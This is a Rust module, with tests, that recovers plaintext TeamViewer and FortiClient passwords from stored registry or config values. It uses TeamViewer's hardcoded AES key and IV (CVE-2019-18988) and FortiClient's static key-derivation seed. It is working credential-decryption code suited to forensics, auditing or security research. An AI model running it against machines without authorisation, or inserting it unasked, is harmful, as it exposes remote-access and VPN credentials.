//! Offline cryptographic recovery helpers for TeamViewer and FortiClient stored credentials.
//!
//! Security invariants:
//! - All symmetric keys, IVs, intermediate SHA-1 digests, and plaintext buffers are wrapped in
//!   `Zeroizing` so sensitive material is overwritten on drop.
//! - Error variants never include ciphertext, keys, or recovered plaintext.

use aes::Aes128;
use cbc::cipher::{
    BlockDecryptMut, KeyIvInit,
    block_padding::{NoPadding, Pkcs7},
};
use des::TdesEde3;
use sha1::{Digest, Sha1};
use thiserror::Error;
use zeroize::Zeroizing;

pub const MAX_CIPHERTEXT_BYTES: usize = 16 * 1024;

/// Documented TeamViewer static AES-128-CBC key (CVE-2019-18988 / Windows Registry values).
pub const TEAMVIEWER_AES_KEY: [u8; 16] = [
    0x06, 0x02, 0x00, 0x00, 0x00, 0xa4, 0x00, 0x00, 0x52, 0x53, 0x41, 0x31, 0x00, 0x04, 0x00, 0x00,
];

/// Documented TeamViewer static AES-128-CBC IV.
pub const TEAMVIEWER_AES_IV: [u8; 16] = [
    0x01, 0x00, 0x01, 0x00, 0x67, 0x24, 0x4f, 0x43, 0x6e, 0x67, 0x62, 0xf2, 0x5e, 0xa8, 0xd7, 0x04,
];

/// Documented FortiClient static key derivation seed (`Enc <hex>`).
pub const FORTICLIENT_KEY_SEED: &[u8] = b"GCC is great";

/// Windows DPAPI blob header prefix (`01000000D08C9DDF0115D1118C7A00C04FC297EB`).
const DPAPI_MAGIC_BYTES: [u8; 20] = [
    0x01, 0x00, 0x00, 0x00, 0xd0, 0x8c, 0x9d, 0xdf, 0x01, 0x15, 0xd1, 0x11, 0x8c, 0x7a, 0x00, 0xc0,
    0x4f, 0xc2, 0x97, 0xeb,
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Error)]
pub enum CryptoError {
    #[error("encrypted credential payload is malformed")]
    Malformed,
    #[error("credential is protected by Windows DPAPI and requires user master key")]
    DpapiProtected,
    #[error("credential decryption or plaintext validation failed")]
    DecryptionFailed,
}

pub struct FortiDecrypted {
    pub plaintext: Zeroizing<String>,
    pub method: &'static str,
}

/// Returns true if raw bytes begin with the Windows DPAPI blob GUID header.
pub fn is_dpapi_blob_bytes(bytes: &[u8]) -> bool {
    bytes.len() >= DPAPI_MAGIC_BYTES.len() && bytes[..DPAPI_MAGIC_BYTES.len()] == DPAPI_MAGIC_BYTES
}

/// Returns true if a hex-encoded string begins with the Windows DPAPI blob GUID header.
pub fn is_dpapi_blob_hex(s: &str) -> bool {
    let trimmed = s.trim();
    if trimmed.len() < DPAPI_MAGIC_BYTES.len() * 2 {
        return false;
    }
    trimmed[..40].eq_ignore_ascii_case("01000000d08c9ddf0115d1118c7a00c04fc297eb")
}

/// Decrypt a TeamViewer `SecurityPasswordAES` / `OptionsPasswordAES` / `ServerPasswordAES` /
/// `ProxyPasswordAES` binary value using TeamViewer's static AES-128-CBC key and IV.
///
/// Decodes null-terminated UTF-16LE plaintext (also supporting PKCS#7-padded UTF-16LE).
pub fn decrypt_teamviewer_aes(ciphertext: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if ciphertext.is_empty()
        || ciphertext.len() > MAX_CIPHERTEXT_BYTES
        || !ciphertext.len().is_multiple_of(16)
    {
        return Err(CryptoError::Malformed);
    }

    let key = Zeroizing::new(TEAMVIEWER_AES_KEY);
    let iv = Zeroizing::new(TEAMVIEWER_AES_IV);
    let mut buf = Zeroizing::new(ciphertext.to_vec());

    let decryptor = cbc::Decryptor::<Aes128>::new_from_slices(key.as_slice(), iv.as_slice())
        .map_err(|_| CryptoError::DecryptionFailed)?;
    let plain = decryptor
        .decrypt_padded_mut::<NoPadding>(&mut buf)
        .map_err(|_| CryptoError::DecryptionFailed)?;

    decode_teamviewer_utf16le(plain)
}

fn decode_teamviewer_utf16le(plain: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if plain.len() < 2 || !plain.len().is_multiple_of(2) {
        return Err(CryptoError::DecryptionFailed);
    }

    // Standard TeamViewer format: null-terminated UTF-16LE zero-padded to a 16-byte block.
    // Check if there is an explicit UTF-16 NUL terminator first.
    let mut units: Vec<u16> = Vec::with_capacity(plain.len() / 2);
    let mut found_nul = false;
    for chunk in plain.chunks_exact(2) {
        let u = u16::from_le_bytes([chunk[0], chunk[1]]);
        if u == 0 {
            found_nul = true;
            break;
        }
        units.push(u);
    }

    let slice_to_decode: &[u8] = if found_nul {
        // Re-validate from collected code units below.
        &plain[..units.len() * 2]
    } else if let Some(unpadded) = strip_valid_pkcs7(plain, 16) {
        if unpadded.len() >= 2 && unpadded.len().is_multiple_of(2) {
            unpadded
        } else {
            plain
        }
    } else {
        plain
    };

    let decoded = decode_utf16le_printable(slice_to_decode)?;
    if decoded.is_empty() {
        return Err(CryptoError::DecryptionFailed);
    }
    Ok(decoded)
}

/// Decrypt a FortiClient `Enc <hex>` credential string (`DATA1`/`DATA2`/`DATA3` or `.conf`).
///
/// Supports FortiClient 5/6/7 `Enc <hex>` blobs where the first 4 bytes are the salt/IV seed
/// hashed via SHA-1 with `b"GCC is great"` for AES-128-CBC or 3DES-CBC.
pub fn decrypt_forticlient_enc(raw_value: &str) -> Result<FortiDecrypted, CryptoError> {
    let trimmed = raw_value.trim();
    if is_dpapi_blob_hex(trimmed) {
        return Err(CryptoError::DpapiProtected);
    }

    let hex_part = strip_enc_prefix(trimmed).ok_or(CryptoError::Malformed)?;
    if is_dpapi_blob_hex(hex_part) {
        return Err(CryptoError::DpapiProtected);
    }
    if hex_part.is_empty()
        || hex_part.len() > MAX_CIPHERTEXT_BYTES * 2
        || !hex_part.len().is_multiple_of(2)
        || !hex_part.bytes().all(|b| b.is_ascii_hexdigit())
    {
        return Err(CryptoError::Malformed);
    }

    let raw = Zeroizing::new(hex::decode(hex_part).map_err(|_| CryptoError::Malformed)?);
    if is_dpapi_blob_bytes(&raw) {
        return Err(CryptoError::DpapiProtected);
    }
    if raw.len() < 12 {
        return Err(CryptoError::Malformed);
    }

    let salt: [u8; 4] = [raw[0], raw[1], raw[2], raw[3]];
    let ct = &raw[4..];

    // Derive SHA-1(salt || "GCC is great") and chained SHA-1(h1).
    let (h1_salt_first, h2_salt_first) = derive_forti_hashes(salt, true);
    // Fallback derivation order SHA-1("GCC is great" || salt).
    let (h1_key_first, h2_key_first) = derive_forti_hashes(salt, false);

    // 1. Try AES-128-CBC when ciphertext length is a multiple of 16 bytes.
    if ct.len().is_multiple_of(16) {
        for h1 in [&h1_salt_first, &h1_key_first] {
            if let Ok(plain) = try_forti_aes128_cbc(ct, salt, h1) {
                return Ok(FortiDecrypted {
                    plaintext: plain,
                    method: "forticlient_enc_aes128_cbc",
                });
            }
        }
    }

    // 2. Try 3DES-CBC when ciphertext length is a multiple of 8 bytes.
    if ct.len().is_multiple_of(8) {
        for (h1, h2) in [
            (&h1_salt_first, &h2_salt_first),
            (&h1_key_first, &h2_key_first),
        ] {
            if let Ok(plain) = try_forti_3des_cbc(ct, salt, h1, h2) {
                return Ok(FortiDecrypted {
                    plaintext: plain,
                    method: "forticlient_enc_3des_cbc",
                });
            }
        }
    }

    Err(CryptoError::DecryptionFailed)
}

fn strip_enc_prefix(s: &str) -> Option<&str> {
    if s.len() >= 4 && s[..4].eq_ignore_ascii_case("enc ") {
        Some(s[4..].trim())
    } else {
        None
    }
}

fn derive_forti_hashes(salt: [u8; 4], salt_first: bool) -> (Zeroizing<[u8; 20]>, Zeroizing<[u8; 20]>) {
    let mut hasher = Sha1::new();
    if salt_first {
        hasher.update(salt);
        hasher.update(FORTICLIENT_KEY_SEED);
    } else {
        hasher.update(FORTICLIENT_KEY_SEED);
        hasher.update(salt);
    }
    let mut h1 = Zeroizing::new([0u8; 20]);
    h1.copy_from_slice(&hasher.finalize());

    let mut h2_hasher = Sha1::new();
    h2_hasher.update(h1.as_slice());
    let mut h2 = Zeroizing::new([0u8; 20]);
    h2.copy_from_slice(&h2_hasher.finalize());

    (h1, h2)
}

fn try_forti_aes128_cbc(
    ct: &[u8],
    salt: [u8; 4],
    h1: &[u8; 20],
) -> Result<Zeroizing<String>, CryptoError> {
    let mut key = Zeroizing::new([0u8; 16]);
    key.copy_from_slice(&h1[..16]);

    let mut iv = Zeroizing::new([0u8; 16]);
    iv[..4].copy_from_slice(&salt);

    // Primary: PKCS#7 padded AES-128-CBC.
    let mut buf = Zeroizing::new(ct.to_vec());
    let dec = cbc::Decryptor::<Aes128>::new_from_slices(key.as_slice(), iv.as_slice())
        .map_err(|_| CryptoError::DecryptionFailed)?;
    if let Ok(unpadded) = dec.decrypt_padded_mut::<Pkcs7>(&mut buf) {
        if let Ok(s) = decode_forti_plaintext(unpadded) {
            return Ok(s);
        }
    }

    // Secondary: zero-padded null-terminated buffer (last byte must be 0x00).
    let mut raw_buf = Zeroizing::new(ct.to_vec());
    let dec_raw = cbc::Decryptor::<Aes128>::new_from_slices(key.as_slice(), iv.as_slice())
        .map_err(|_| CryptoError::DecryptionFailed)?;
    if let Ok(plain) = dec_raw.decrypt_padded_mut::<NoPadding>(&mut raw_buf) {
        if plain.last() == Some(&0) {
            if let Ok(s) = decode_forti_plaintext_zero_terminated(plain) {
                return Ok(s);
            }
        }
    }

    Err(CryptoError::DecryptionFailed)
}

fn try_forti_3des_cbc(
    ct: &[u8],
    salt: [u8; 4],
    h1: &[u8; 20],
    h2: &[u8; 20],
) -> Result<Zeroizing<String>, CryptoError> {
    let mut key = Zeroizing::new([0u8; 24]);
    key[..20].copy_from_slice(h1);
    key[20..24].copy_from_slice(&h2[..4]);

    let mut iv = Zeroizing::new([0u8; 8]);
    iv[..4].copy_from_slice(&salt);

    let mut buf = Zeroizing::new(ct.to_vec());
    let dec = cbc::Decryptor::<TdesEde3>::new_from_slices(key.as_slice(), iv.as_slice())
        .map_err(|_| CryptoError::DecryptionFailed)?;
    if let Ok(unpadded) = dec.decrypt_padded_mut::<Pkcs7>(&mut buf) {
        if let Ok(s) = decode_forti_plaintext(unpadded) {
            return Ok(s);
        }
    }

    let mut raw_buf = Zeroizing::new(ct.to_vec());
    let dec_raw = cbc::Decryptor::<TdesEde3>::new_from_slices(key.as_slice(), iv.as_slice())
        .map_err(|_| CryptoError::DecryptionFailed)?;
    if let Ok(plain) = dec_raw.decrypt_padded_mut::<NoPadding>(&mut raw_buf) {
        if plain.last() == Some(&0) {
            if let Ok(s) = decode_forti_plaintext_zero_terminated(plain) {
                return Ok(s);
            }
        }
    }

    Err(CryptoError::DecryptionFailed)
}

fn decode_forti_plaintext(bytes: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if bytes.is_empty() {
        return Err(CryptoError::DecryptionFailed);
    }
    // Check UTF-16LE first if even length and contains interleaved zero high bytes.
    if bytes.len() >= 2
        && bytes.len().is_multiple_of(2)
        && looks_like_utf16le(bytes)
    {
        if let Ok(s) = decode_utf16le_printable(bytes) {
            if !s.is_empty() {
                return Ok(s);
            }
        }
    }
    let trimmed = trim_trailing_nuls(bytes);
    decode_utf8_printable(trimmed)
}

fn decode_forti_plaintext_zero_terminated(bytes: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if bytes.len() >= 2 && bytes.len().is_multiple_of(2) && looks_like_utf16le(bytes) {
        let mut units = Vec::new();
        for chunk in bytes.chunks_exact(2) {
            let u = u16::from_le_bytes([chunk[0], chunk[1]]);
            if u == 0 {
                break;
            }
            units.push(u);
        }
        let end = units.len() * 2;
        if end > 0 && bytes[end..].iter().all(|&b| b == 0) {
            return decode_utf16le_printable(&bytes[..end]);
        }
    }
    let nul_pos = bytes.iter().position(|&b| b == 0).unwrap_or(bytes.len());
    if nul_pos == 0 || !bytes[nul_pos..].iter().all(|&b| b == 0) {
        return Err(CryptoError::DecryptionFailed);
    }
    decode_utf8_printable(&bytes[..nul_pos])
}

fn looks_like_utf16le(bytes: &[u8]) -> bool {
    let pairs = bytes.len() / 2;
    if pairs == 0 {
        return false;
    }
    let zero_hi = bytes.chunks_exact(2).filter(|c| c[1] == 0).count();
    zero_hi * 2 >= pairs && bytes[0] != 0
}

fn trim_trailing_nuls(bytes: &[u8]) -> &[u8] {
    let mut end = bytes.len();
    while end > 0 && bytes[end - 1] == 0 {
        end -= 1;
    }
    &bytes[..end]
}

fn decode_utf8_printable(bytes: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if bytes.is_empty() {
        return Err(CryptoError::DecryptionFailed);
    }
    let s = std::str::from_utf8(bytes).map_err(|_| CryptoError::DecryptionFailed)?;
    if s.chars().any(|c| c.is_control() && c != '\t') {
        return Err(CryptoError::DecryptionFailed);
    }
    Ok(Zeroizing::new(s.to_owned()))
}

fn decode_utf16le_printable(bytes: &[u8]) -> Result<Zeroizing<String>, CryptoError> {
    if bytes.is_empty() || !bytes.len().is_multiple_of(2) {
        return Err(CryptoError::DecryptionFailed);
    }
    let units = bytes
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]));
    let mut out = Zeroizing::new(String::new());
    for ch in char::decode_utf16(units) {
        let c = ch.map_err(|_| CryptoError::DecryptionFailed)?;
        if c == '\0' {
            break;
        }
        if c.is_control() && c != '\t' {
            return Err(CryptoError::DecryptionFailed);
        }
        out.push(c);
    }
    if out.is_empty() {
        return Err(CryptoError::DecryptionFailed);
    }
    Ok(out)
}

fn strip_valid_pkcs7(data: &[u8], block_size: usize) -> Option<&[u8]> {
    let &pad = data.last()?;
    let pad_len = pad as usize;
    if pad_len == 0 || pad_len > block_size || pad_len > data.len() {
        return None;
    }
    if data[data.len() - pad_len..].iter().all(|&b| b == pad) {
        Some(&data[..data.len() - pad_len])
    } else {
        None
    }
}

/// Test-only synthetic TeamViewer AES-128-CBC encryptor (null-terminated UTF-16LE zero-padded).
#[cfg(test)]
pub fn encrypt_teamviewer_aes(password: &str) -> Vec<u8> {
    use cbc::cipher::BlockEncryptMut;
    let mut plain: Vec<u8> = password
        .encode_utf16()
        .chain(std::iter::once(0u16))
        .flat_map(u16::to_le_bytes)
        .collect();
    let padded_len = plain.len().div_ceil(16) * 16;
    plain.resize(padded_len, 0);
    let encryptor =
        cbc::Encryptor::<Aes128>::new_from_slices(&TEAMVIEWER_AES_KEY, &TEAMVIEWER_AES_IV)
            .expect("valid teamviewer key/iv");
    encryptor
        .encrypt_padded_mut::<NoPadding>(&mut plain, padded_len)
        .expect("block-aligned")
        .to_vec()
}

/// Test-only synthetic FortiClient `Enc <hex>` AES-128-CBC encryptor.
#[cfg(test)]
pub fn encrypt_forticlient_aes128(password: &str, salt: [u8; 4]) -> String {
    use cbc::cipher::BlockEncryptMut;
    let (h1, _) = derive_forti_hashes(salt, true);
    let key = &h1[..16];
    let mut iv = [0u8; 16];
    iv[..4].copy_from_slice(&salt);

    let msg = password.as_bytes();
    let mut buf = vec![0u8; msg.len() + 16];
    buf[..msg.len()].copy_from_slice(msg);
    let enc = cbc::Encryptor::<Aes128>::new_from_slices(key, &iv).expect("valid key/iv");
    let ct = enc
        .encrypt_padded_mut::<Pkcs7>(&mut buf, msg.len())
        .expect("encrypt");
    let mut out = Vec::with_capacity(4 + ct.len());
    out.extend_from_slice(&salt);
    out.extend_from_slice(ct);
    format!("Enc {}", hex::encode(out))
}

/// Test-only synthetic FortiClient `Enc <hex>` 3DES-CBC encryptor.
#[cfg(test)]
pub fn encrypt_forticlient_3des(password: &str, salt: [u8; 4]) -> String {
    use cbc::cipher::BlockEncryptMut;
    let (h1, h2) = derive_forti_hashes(salt, true);
    let mut key = [0u8; 24];
    key[..20].copy_from_slice(h1.as_slice());
    key[20..24].copy_from_slice(&h2[..4]);
    let mut iv = [0u8; 8];
    iv[..4].copy_from_slice(&salt);

    let msg = password.as_bytes();
    let mut buf = vec![0u8; msg.len() + 8];
    buf[..msg.len()].copy_from_slice(msg);
    let enc = cbc::Encryptor::<TdesEde3>::new_from_slices(&key, &iv).expect("valid key/iv");
    let ct = enc
        .encrypt_padded_mut::<Pkcs7>(&mut buf, msg.len())
        .expect("encrypt");
    let mut out = Vec::with_capacity(4 + ct.len());
    out.extend_from_slice(&salt);
    out.extend_from_slice(ct);
    format!("Enc {}", hex::encode(out))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn roundtrips_teamviewer_aes128_cbc_utf16le() {
        let ct = encrypt_teamviewer_aes("TvUnattended#2025!");
        let recovered = decrypt_teamviewer_aes(&ct).unwrap();
        assert_eq!(recovered.as_str(), "TvUnattended#2025!");

        // Rejects non-block-aligned or empty payloads.
        assert_eq!(decrypt_teamviewer_aes(&[]), Err(CryptoError::Malformed));
        assert_eq!(
            decrypt_teamviewer_aes(&[1, 2, 3]),
            Err(CryptoError::Malformed)
        );
    }

    #[test]
    fn roundtrips_forticlient_enc_aes128_and_3des() {
        let enc_aes = encrypt_forticlient_aes128("FortiCorpPass!99", [0x12, 0x34, 0x56, 0x78]);
        let dec_aes = decrypt_forticlient_enc(&enc_aes).unwrap();
        assert_eq!(dec_aes.plaintext.as_str(), "FortiCorpPass!99");
        assert_eq!(dec_aes.method, "forticlient_enc_aes128_cbc");

        let enc_3des = encrypt_forticlient_3des("FortiLegacy#42", [0xaa, 0xbb, 0xcc, 0xdd]);
        let dec_3des = decrypt_forticlient_enc(&enc_3des).unwrap();
        assert_eq!(dec_3des.plaintext.as_str(), "FortiLegacy#42");
        assert_eq!(dec_3des.method, "forticlient_enc_3des_cbc");

        // Detects Windows DPAPI blob without leaking it.
        let dpapi = "Enc 01000000d08c9ddf0115d1118c7a00c04fc297eb01000000deadbeef";
        assert_eq!(
            decrypt_forticlient_enc(dpapi).err(),
            Some(CryptoError::DpapiProtected)
        );
    }
}
